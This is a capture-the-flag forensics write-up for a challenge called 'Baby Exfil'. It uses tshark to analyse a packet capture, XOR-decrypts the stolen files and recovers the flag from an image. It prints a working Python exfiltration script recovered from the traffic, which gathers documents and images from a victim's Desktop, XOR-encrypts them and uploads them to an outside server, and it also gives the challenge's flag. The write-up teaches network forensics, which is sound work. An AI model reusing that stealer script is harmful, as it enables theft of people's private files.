# Baby Exfil Writeup

**Category:** Forensics
**Points:** 500
**Author:** 0x157

## TL;DR

Someone stole files from a computer, encrypted them, and sent them over the network. We intercept the traffic, reverse the encryption, and find the flag hidden in one of the stolen images.

**Flag:** `uoftctf{b4by_w1r3sh4rk_an4lys1s}`

---

## The Setup

We're given a `.pcapng` file - basically a recording of network traffic. The challenge description tells us there's "suspicious network activity" and hints at data theft. Time to play detective!

## Step 1: What Are We Dealing With?

First, let's see what kind of traffic is in this capture. I used `tshark` to get a quick overview:

```bash
tshark -r final.pcapng -qz io,phs
```

This shows us the protocols used - HTTP, DNS, TLS, QUIC... pretty normal stuff. But HTTP traffic without encryption? That's interesting in 2026. Let's dig into that.

## Step 2: Finding the Suspicious Activity

Looking at the HTTP requests:

```bash
tshark -r final.pcapng -Y "http" -T fields -e http.request.method -e http.request.uri -e http.host
```

Output:
```
GET  /              35.238.80.16:8000
GET  /JdRlPr1.py    35.238.80.16:8000
POST /upload        34.134.77.90:8080
POST /upload        34.134.77.90:8080
POST /upload        34.134.77.90:8080
... (more uploads)
```

Now THAT'S suspicious! Someone downloaded a Python script and then started uploading stuff to a different server. Classic exfiltration pattern.

## Step 3: What's in That Python Script?

Let's extract and read that `.py` file:

```bash
tshark -r final.pcapng -qz "follow,tcp,ascii,42"
```

And here's the juicy part:

```python
import os
import requests

key = "G0G0Squ1d3Ncrypt10n"
server = "http://34.134.77.90:8080/upload"

def xor_file(data, key):
    result = bytearray()
    for i in range(len(data)):
        result.append(data[i] ^ ord(key[i % len(key)]))
    return bytes(result)

base_path = r"C:\Users\squid\Desktop"
extensions = ['.docx', '.png', ".jpeg", ".jpg"]

for root, dirs, files in os.walk(base_path):
    for file in files:
        if any(file.endswith(ext) for ext in extensions):
            filepath = os.path.join(root, file)
            try:
                with open(filepath, 'rb') as f:
                    content = f.read()

                encrypted = xor_file(content, key)
                hex_data = encrypted.hex()
                requests.post(server, files={'file': (file, hex_data)})

                print(f"Sent: {file}")
            except:
                pass
```

So here's what the attacker did:
1. Grabbed all images and documents from the victim's Desktop
2. XOR encrypted them with the key `G0G0Squ1d3Ncrypt10n`
3. Converted to hex and uploaded to their server

The beauty of XOR encryption? It's symmetric - the same operation that encrypts also decrypts! We have the key, so we can reverse everything.

## Step 4: Extract the Stolen Files

I exported all HTTP objects from the pcap:

```bash
tshark -r final.pcapng --export-objects http,./extracted_http
```

This gave us several `upload` files containing the stolen data in multipart form format.

## Step 5: Decrypt Everything

I wrote a quick Python script to:
1. Parse the multipart form data to get filenames and hex content
2. Convert hex back to bytes
3. XOR decrypt with the same key
4. Save the recovered files

```python
#!/usr/bin/env python3
import os
import re

key = "G0G0Squ1d3Ncrypt10n"

def xor_decrypt(data, key):
    result = bytearray()
    for i in range(len(data)):
        result.append(data[i] ^ ord(key[i % len(key)]))
    return bytes(result)

# Process each upload file, extract hex data, decrypt, save
# ... (full script in the challenge directory)
```

Running this recovered 5 files:
- `3G2BHzj.jpeg` (391 KB)
- `fZQ6WcI.png` (738 KB)
- `HNderw.png` (493 KB)
- `oMdVph0.jpeg` (59 KB)
- `wYTCtRu.jpeg` (191 KB)

## Step 6: Find the Flag

I checked each recovered image and found the flag embedded as text overlay in `HNderw.png`:

![Flag Image](decrypted/decrypted_HNderw.png)

The flag is right there on the image: **`uoftctf{b4by_w1r3sh4rk_an4lys1s}`**

---

## Key Takeaways

1. **Always check HTTP traffic** - Unencrypted HTTP is a goldmine for forensics
2. **XOR encryption is reversible** - If you have the key (or can find it), decryption is trivial
3. **Follow the breadcrumbs** - The attacker downloaded their tool before using it, which revealed their entire methodology
4. **Check images visually** - Sometimes the flag isn't hidden in metadata or steganography - it's just... there

## Tools Used

- `tshark` - Command-line Wireshark for packet analysis
- `Python` - For decryption scripting
- `exiftool` - Checking image metadata
- `binwalk` / `zsteg` - Steganography analysis (ended up not needed)

---

*This was a fun "baby" challenge that teaches the basics of network forensics and data exfiltration analysis. The name "baby_w1r3sh4rk" in the flag is a nice touch!*
